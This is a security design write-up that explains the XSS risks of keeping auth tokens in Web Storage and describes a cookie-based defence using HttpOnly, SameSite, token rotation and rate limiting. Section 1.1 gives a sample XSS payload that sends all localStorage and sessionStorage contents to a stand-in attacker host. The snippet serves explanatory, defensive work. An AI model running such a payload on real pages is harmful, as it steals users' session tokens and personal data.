# Security Risk Analysis & Architecture: Browser Storage vs. HTTP-Only SameSite Cookies

## 1. Risks of Storing Authentication & Profile Data in `localStorage` / `sessionStorage`

### 1.1 Full Exposure to Cross-Site Scripting (XSS)
Both `window.localStorage` and `window.sessionStorage` are synchronous JavaScript Web Storage APIs accessible to **any script executing in the same origin** (`scheme + host + port`). Unlike `HttpOnly` cookies, Web Storage has no mechanism to isolate sensitive credentials from the JavaScript runtime.

If an attacker achieves arbitrary script execution via:
- **Reflected or Stored XSS** in application templates, markdown renderers, or rich-text inputs,
- **DOM-based XSS** via unsafe sinks (`innerHTML`, `eval`, `dangerouslySetInnerHTML`, URL fragments), or
- **Supply-Chain / Third-Party Script Compromise** (compromised npm packages, analytics tags, chat widgets, ad scripts, or CDN assets),

a single payload can silently exfiltrate every stored token and profile record:

```js
// Exfiltrates all tokens and PII in one call
navigator.sendBeacon(
  "https://attacker.example/collect",
  JSON.stringify({
    local: { ...localStorage },
    session: { ...sessionStorage }
  })
);
```

### 1.2 Persistent Token Theft & Session Hijacking
- **Cross-tab & cross-session persistence (`localStorage`)**: Data in `localStorage` has no automatic expiration (`Expires` / `Max-Age`) and persists across browser restarts until explicitly cleared. Even if a user closes the tab, an exfiltrated long-lived bearer token remains usable from anywhere in the world.
- **`sessionStorage` is not XSS-safe**: While `sessionStorage` is scoped to a single top-level browsing context (tab) and cleared when the tab closes, any XSS payload executing within that tab still has full read/write access to `sessionStorage` and can transmit the stolen token off-device before the tab is closed.
- **No transport or origin-request guardrails**: Because tokens stored in Web Storage must be manually attached by JS (typically via `Authorization: Bearer <token>`), they cannot benefit from browser-enforced `HttpOnly`, `Secure`, or `SameSite` cookie protections.

### 1.3 Sensitive Profile Data & PII Leakage
Storing user profile objects (emails, phone numbers, internal user IDs, roles, account flags) in `localStorage`/`sessionStorage` exposes Personally Identifiable Information (PII) to:
- Malicious browser extensions or shared-machine local disk inspection (Web Storage is persisted in unencrypted SQLite/LevelDB files on disk by Chromium/Firefox).
- XSS harvesting for targeted phishing or credential stuffing.
- Client-side tampering (an attacker or malicious script can mutate cached roles/flags in Web Storage if client logic trusts them).

---

## 2. Defense-in-Depth Cookie & Token Architecture

Following the [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html), this module replaces Web Storage token handling with a hardened cookie-based pipeline:

| Control | `localStorage` / `sessionStorage` | Implemented Pipeline (`HttpOnly` Cookies) |
| :--- | :--- | :--- |
| **JS Readability (`document.cookie` / DOM)** | Fully readable by any JS | **Blocked** via `HttpOnly` flag; XSS cannot read token bytes |
| **Transport Security** | App must enforce HTTPS manually | **`Secure` flag** ensures browsers only transmit over HTTPS (except localhost dev) |
| **Cross-Site Request Forgery (CSRF)** | Not automatically sent, so immune to classic CSRF | **`SameSite=Lax`** blocks cross-site `POST`/`PUT`/`DELETE` cookie transmission; optional `Origin`/`Referer` check adds defense-in-depth |
| **Cryptographic Integrity** | Often opaque or unsigned JSON | **HMAC-SHA256 (`HS256`) signed JWT** with `iss`, `aud`, `sub`, `jti`, `iat`, `exp` |
| **Token Lifetime & Blast Radius** | Often long-lived single JWT | **Short-lived Access Token (15 min)** + **Rotating Refresh Token (7 days)** |
| **Replay / Theft Detection** | Cannot detect stolen static JWT replay | **Refresh Token Rotation + Family Reuse Detection** revokes entire session on replay |
| **Brute-Force / ID Enumeration** | Vulnerable without throttling | **Sliding-Window Rate Limiter** (`X-RateLimit-*` + `429 Retry-After`) |

---

## 3. Mitigating Residual Threats

### 3.1 XSS with `HttpOnly` Cookies
While `HttpOnly` prevents an XSS payload from **stealing** the raw JWT for offline replay from another machine, an active XSS script in the browser can still issue authenticated `fetch()` calls on the user's behalf while the page is open. Therefore:
- Strict **Content-Security-Policy (CSP)** headers (`default-src 'self'; script-src 'self'`) and output escaping remain mandatory.
- Short access token lifetimes (15 minutes) and server-side refresh family revocation ensure sessions can be invalidated immediately on logout or anomaly detection.

### 3.2 CSRF with `SameSite=Lax`
`SameSite=Lax` prevents cookies from being attached to cross-site state-changing requests (`POST`, `PUT`, `PATCH`, `DELETE`, `fetch`, `XHR`, forms) while still allowing normal top-level `GET` navigation links. For additional protection on state-changing endpoints (`/auth/refresh`, `/auth/logout`), the middleware also supports strict `Origin` / `Referer` verification when present.

### 3.3 Token Rotation & Reuse Detection
- Each login creates a **token family** (`familyId`) backed by the token store.
- Refresh tokens are cryptographically random / signed with unique `jti` values; only a **SHA-256 hash** of the refresh token is stored server-side.
- Calling `POST /auth/refresh` atomically marks the presented refresh token as used/rotated and issues a new `(accessToken, refreshToken)` pair in the same family.
- **Reuse Detection**: If a previously rotated refresh token is presented again (indicating either the attacker or legitimate user replayed an already-rotated token), the server immediately **revokes the entire token family** and clears cookies, forcing re-authentication.

### 3.4 Sliding-Window Rate Limiting Against Brute-Force & ID Guessing
Fixed-window rate limiters suffer from boundary burst attacks (allowing `2 × limit` requests across a window boundary). This module implements a **Sliding Window Counter** algorithm:

$$\text{estimatedCount} = \text{prevWindowCount} \times \left(1 - \frac{\text{elapsedInCurrentWindow}}{\text{windowSize}}\right) + \text{currWindowCount}$$

- **Constant $O(1)$ memory per key** (stores only two counters per active key instead of an unbounded timestamp array).
- **Smooth burst protection** across window boundaries.
- Applied with strict thresholds on:
  - `POST /auth/login` (keyed by IP and IP+username to stop credential stuffing / password spraying),
  - `POST /auth/refresh` (to stop refresh token probing), and
  - `GET /api/users/:id` (to stop automated user ID enumeration/guessing, paired with strict RBAC/ownership checks).
- Exposes standard headers: `X-RateLimit-Limit`, `X-RateLimit-Remaining`, `X-RateLimit-Reset`, and `Retry-After` on HTTP `429`.
